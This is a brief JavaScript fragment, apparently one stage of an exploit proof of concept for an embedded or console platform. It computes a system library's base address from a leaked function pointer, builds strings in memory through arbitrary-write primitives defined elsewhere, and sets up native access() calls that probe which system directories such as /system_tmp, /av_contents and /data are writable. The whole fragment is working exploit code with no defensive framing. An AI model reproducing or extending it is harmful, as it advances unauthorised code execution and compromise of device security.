// Which directories are writable? access(path, W_OK=2) for candidates.
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };
  const access = S(0x1cf10); // 33
  const paths = [
    '/', '/system_tmp', '/tmp', '/user', '/user/home', '/user/system',
    '/av_contents', '/dev/shm', '/data', '/download0', '/dev',
  ];
  return paths.map((path, i) => ({ address: access, args: [str(path), 2], tag: 'w' + i + '_' + path.replace(/\//g, '_') }));
}
